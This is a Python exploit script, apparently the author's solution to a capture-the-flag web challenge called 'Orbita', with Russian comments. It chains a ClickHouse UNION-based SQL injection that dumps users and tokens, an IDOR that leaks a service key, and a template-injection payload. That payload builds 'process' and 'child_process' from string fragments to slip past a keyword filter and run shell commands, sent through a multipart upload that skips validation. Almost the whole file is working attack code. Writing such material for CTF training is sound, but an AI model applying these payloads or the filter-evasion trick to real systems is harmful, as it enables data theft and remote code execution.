#!/usr/bin/env python3
# Орбита (web) — sploit (авторская цепочка)
# usage: python3 sploit.py http://HOST:PORT
#
# ClickHouse-инъекция -> дамп пользователей -> IDOR-утечка сервисного ключа
# -> доступ к конвейеру -> typed-RPC rehydration gadget (обход валидатора
# через multipart) -> RCE -> флаг.
import json
import re
import sys

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080").rstrip("/")
s = requests.Session()


def audit(actor):
    return s.get(f"{BASE}/api/operator/audit", params={"actor": actor}).json()["rows"]


# 0) демо-оператор: в конвейер команд его не пускают — сначала нужен чужой
#    сервисный ключ.
s.post(f"{BASE}/api/auth/login",
       json={"login": "demo", "password": "demo12345"}).raise_for_status()

# 1) ClickHouse-инъекция в сводке журнала аудита: параметр actor подставляется
#    в "message LIKE '%<q>%'" без экранирования. Все колонки строковые, поэтому
#    UNION ALL сходится по типам и вытаскивает данные из других таблиц.
#    Находим сервисного инженера (не demo) и id его ключа.
users = audit("%' UNION ALL SELECT 'U', login, role FROM users -- ")
engineers = {row[1] for row in users if row[2] == "engineer"}
tokens = audit("%' UNION ALL SELECT 'T', id, login FROM api_tokens -- ")
token_id = next(row[1] for row in tokens if row[2] in engineers)

# 2) IDOR: подтверждение отзыва ключа не проверяет владельца и отдаёт сам
#    секрет, хотя для подтверждения достаточно имени ключа.
message = s.get(f"{BASE}/api/tokens/{token_id}/revoke-confirm").json()["message"]
service_key = re.search(r"orb_[0-9a-f]+", message).group(0)

# 3) typed-RPC gadget: Report -> Template{engine:"micro"} интерполирует ${...}
#    через new Function (SSTI). source проходит фильтр ключевых слов
#    (require|process|Function|constructor|module|...), поэтому идентификаторы
#    собираются конкатенацией.
src = ("${this['pro'+'cess']['getBuiltin'+'Mod'+'ule']('child_'+'pro'+'cess')"
       "['exec'+'Sync']('sh scripts/restore-from-backups.sh')}")
manifest = {
    "$t": "Report",
    "title": "recovery",
    "template": {"$t": "Template", "engine": "micro", "source": src},
    "data": {},
}

# 4) Интерактивный JSON-путь валидирует движок шаблона — micro отклоняется (422).
#    Импорт профиля (multipart-файл, поле manifest) валидацию пропускает.
r = s.post(
    f"{BASE}/api/operator/import",
    headers={"X-Service-Key": service_key},
    files={"manifest": ("manifest.json", json.dumps(manifest), "application/json")},
)

# 5) в ответе — вывод restore-скрипта, а в нём квитанция с флагом.
print(r.json()["result"]["rendered"])
